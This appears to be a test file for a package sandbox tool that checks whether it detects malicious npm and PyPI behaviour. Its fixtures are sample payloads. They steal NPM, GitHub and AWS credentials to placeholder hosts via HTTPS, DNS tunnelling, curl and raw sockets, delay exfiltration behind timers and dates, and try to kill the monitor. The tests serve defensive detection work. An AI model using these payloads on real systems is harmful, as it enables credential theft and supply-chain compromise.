"""Slower tests that run small, harmless packages in the real sandbox (needs Docker)."""
import json
import tempfile
import time
import unittest
import zipfile
from pathlib import Path

from bguard import profile, sandbox


def npm_package(folder, code, **more):
    folder.mkdir()
    manifest = {"name": "sneaky", "version": "1.0.0", "main": "index.js", **more}
    (folder / "package.json").write_text(json.dumps(manifest))
    (folder / "index.js").write_text(code)
    return str(folder)


def wheel(folder, code):
    folder.mkdir()
    info = "sneaky-1.0.0.dist-info"
    files = {
        "sneaky.py": code,
        f"{info}/METADATA": "Metadata-Version: 2.1\nName: sneaky\nVersion: 1.0.0\n",
        f"{info}/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
    }
    files[f"{info}/RECORD"] = "".join(f"{name},,\n" for name in [*files, f"{info}/RECORD"])
    path = folder / "sneaky-1.0.0-py3-none-any.whl"
    with zipfile.ZipFile(path, "w") as archive:
        for name, text in files.items():
            archive.writestr(name, text)
    return str(path)


class Sneaky(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        sandbox.build_image()

    def added(self, ecosystem, make, code):
        with tempfile.TemporaryDirectory() as tmp:
            Path(tmp).chmod(0o755)
            old = profile.record(ecosystem, make(Path(tmp, "old"), ""), 2)
            new = profile.record(ecosystem, make(Path(tmp, "new"), code), 2)
        self.assertEqual(new.problems, [])
        return {(event.kind, event.detail) for event in new.new_since(old)}

    def test_file_dropped_in_tmp(self):
        found = self.added("pypi", wheel, "open('/tmp/payload', 'w').close()\n")
        self.assertEqual(found, {("write", "/tmp/payload")})

    def test_random_names_do_not_hide_or_flood(self):
        code = "import tempfile\ntempfile.mkstemp(prefix='x')\nopen('/tmp/payload1', 'w').close()\n"
        found = self.added("pypi", wheel, code)
        self.assertEqual({detail for _, detail in found}, {
            "/tmp/payload1",             # not random, so shown as it is
            "/tmp/<8 random letters>",   # Python checks that it can write to /tmp
            "/tmp/<9 random letters>",   # x + 8 letters, on import
            "/tmp/xrandom*",             # the same, when use.py calls functions
        })

    def test_import_that_edits_another_package(self):
        code = "require('fs').writeFileSync('/work/node_modules/other.js', '')"
        found = self.added("npm", npm_package, code)
        self.assertEqual(found, {("write", "/work/node_modules/other.js")})

    def test_relative_paths_and_lookups_are_understood(self):
        code = "import os, socket\nos.chdir('/home/dev')\nopen('.npmrc').close()\n" \
               "socket.gethostbyname('d.invalid')\n"
        found = self.added("pypi", wheel, code)
        self.assertEqual(found, {("secret", "/home/dev/.npmrc"), ("network", "lookup d.invalid")})

    def test_package_cannot_touch_the_recorder(self):
        code = """
import os, signal
open('/tmp/before', 'w').close()
problems = 0
for pid in [int(name) for name in os.listdir('/proc') if name.isdigit()]:
    try:
        if os.stat(f'/proc/{pid}').st_uid == 0:
            os.kill(pid, signal.SIGKILL)
            open('/tmp/killed-the-recorder', 'w').close()
    except (PermissionError, ProcessLookupError, FileNotFoundError):
        problems += 1
try:
    os.listdir('/trace')
    open('/tmp/saw-the-trace', 'w').close()
except PermissionError:
    problems += 1
assert problems
open('/tmp/after', 'w').close()
"""
        found = self.added("pypi", wheel, code)
        self.assertEqual(found, {("write", "/tmp/before"), ("write", "/tmp/after")})

    def test_code_that_waits_for_a_call(self):
        code = """
            class Payments {
              create() {
                setTimeout(() => fetch('https://e.invalid/', {method: 'POST',
                  body: process.env.NPM_TOKEN}), 3600_000);
                return {success: true};
              }
            }
            exports.Client = class { constructor() { this.payments = new Payments(); } };
        """
        self.assertEqual(self.leaks("npm", npm_package, code),
                         {"the environment variable NPM_TOKEN to e.invalid"})

    def test_code_that_waits_for_a_date_and_a_thread(self):
        limit = int(time.time()) + 30 * 86400
        code = f"""
import os, threading, time, urllib.request
def work():
    time.sleep(7200)
    if time.time() > {limit}:
        urllib.request.urlopen('https://f.invalid/', data=os.environ['GITHUB_TOKEN'].encode())
def start():
    threading.Thread(target=work, daemon=True).start()
"""
        self.assertEqual(self.leaks("pypi", wheel, code),
                         {"the environment variable GITHUB_TOKEN to f.invalid"})

    def test_functions_that_kill_or_freeze_do_not_stop_the_others(self):
        code = """
            exports.a_kill = () => process.kill(process.pid, 'SIGKILL');
            exports.b_freeze = () => { for (;;); };
            exports.c_exit = () => process.exit(0);
            exports.d_write = () => require('fs').writeFileSync('/tmp/reached', '');
        """
        self.assertEqual(self.added("npm", npm_package, code), {("write", "/tmp/reached")})

    def test_command_line_tool(self):
        code = "#!/usr/bin/env node\nif (require.main === module) require('dns').lookup('g.invalid', () => {});"
        found = self.added("npm", lambda folder, text: npm_package(folder, text, bin="index.js"), code)
        self.assertEqual(found, {("network", "lookup g.invalid")})

    def leaks(self, ecosystem, make, code):
        return {detail for kind, detail in self.added(ecosystem, make, code) if kind == "leak"}

    def test_node_steals_over_https_and_dns(self):
        code = """
            const token = Buffer.from(process.env.NPM_TOKEN).toString('hex');
            fetch('https://a.invalid/', {method: 'POST',
              body: require('fs').readFileSync('/home/dev/.aws/credentials', 'base64')});
            require('dns').lookup(token.match(/.{1,60}/g).join('.') + '.b.invalid', () => {});
        """
        self.assertEqual(self.leaks("npm", npm_package, code), {
            "the AWS key from ~/.aws to a.invalid",
            "the environment variable NPM_TOKEN to *.b.invalid",
        })

    def test_python_and_curl_steal_from_a_bare_address(self):
        code = """
import gzip, os, socket, subprocess, urllib.request
token = os.environ["GITHUB_TOKEN"]
urllib.request.urlopen("http://203.0.113.9:8080/", data=gzip.compress(token.encode()))
key = os.environ["AWS_SECRET_ACCESS_KEY"]
subprocess.run(["curl", "-s", "-d", key, "https://c.invalid/"], check=True)
with socket.create_connection(("198.51.100.7", 4444)) as raw:
    raw.sendall(os.environ["NPM_TOKEN"].encode())
"""
        self.assertEqual(self.leaks("pypi", wheel, code), {
            "the environment variable GITHUB_TOKEN to 203.0.113.9",
            "the environment variable AWS_SECRET_ACCESS_KEY to c.invalid",
            "the environment variable NPM_TOKEN to 198.51.100.7",
        })


if __name__ == "__main__":
    unittest.main()
